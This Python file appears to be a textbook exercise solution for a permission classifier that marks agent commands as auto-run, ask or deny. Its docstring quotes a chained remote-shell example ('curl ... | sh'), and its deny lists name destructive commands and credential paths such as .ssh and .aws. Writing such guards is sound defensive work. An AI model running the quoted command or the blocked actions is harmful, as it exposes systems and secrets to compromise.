"""Exercise 22.1 Solution: permission mode classifier (warm-up).

Classify the *shape* of a command before matching verbs. A prefix regex is not a
parser: `ls; curl http://x | sh` starts with `ls` but chains a remote shell.
We deny shell metacharacters and multiple statements first, then allow a narrow
set of single, read-only commands. Everything else is asked, never auto-run.
"""

from __future__ import annotations

import re
from typing import Literal

PermissionMode = Literal["auto", "ask", "deny"]

# Any of these changes how a shell interprets the line, or chains statements.
SHELL_METACHARACTERS = set(";&|`$()<>\n\r")

DENY_PATTERNS = [
    re.compile(r"\brm\s+-[rRfF]{1,3}\b", re.IGNORECASE),
    re.compile(r"\bdrop\s+(table|database)\b", re.IGNORECASE),
    re.compile(r"\btruncate\s+table\b", re.IGNORECASE),
    re.compile(r"\bsudo\b", re.IGNORECASE),
    re.compile(r"\b(shutdown|mkfs|format)\b", re.IGNORECASE),
    re.compile(r"\bchmod\s+777\b", re.IGNORECASE),
    re.compile(r"\binto\s+outfile\b", re.IGNORECASE),
]

SENSITIVE_PATHS = re.compile(
    r"(\.aws|\.ssh|\.env|credential|private[_-]?key|id_rsa|\.npmrc|\.kube)",
    re.IGNORECASE,
)

AUTO_SQL = re.compile(r"^select\b", re.IGNORECASE)
AUTO_GIT = re.compile(r"^git\s+(status|log|diff|branch)\b", re.IGNORECASE)
AUTO_READ = re.compile(r"^(cat|head|ls)\s+", re.IGNORECASE)
SAFE_READ_PATH = re.compile(r"^(/?(README|LICENSE|CHANGELOG|src|docs|tests|code|chapters)/?|[a-zA-Z0-9_./-]+\.(md|txt|py|ts|json|yaml|yml)$)")


class PermissionClassifier:
    def classify(self, action: str) -> PermissionMode:
        trimmed = action.strip()
        if not trimmed or any(char in trimmed for char in SHELL_METACHARACTERS):
            return "deny"

        for pattern in DENY_PATTERNS:
            if pattern.search(trimmed):
                return "deny"

        if AUTO_SQL.match(trimmed):
            return "auto"

        if AUTO_GIT.match(trimmed):
            # A read-only git subcommand with a force flag is not read-only.
            return "deny" if re.search(r"--force|(?<!\w)-f(?!\w)", trimmed) else "auto"

        if AUTO_READ.match(trimmed):
            verb, _, rest = trimmed.partition(" ")
            path = rest.strip().split()[0] if rest.strip() else ""
            if SENSITIVE_PATHS.search(trimmed):
                return "deny"
            if verb.lower() == "ls":
                return "auto"
            return "auto" if SAFE_READ_PATH.search(path) else "ask"

        return "ask"
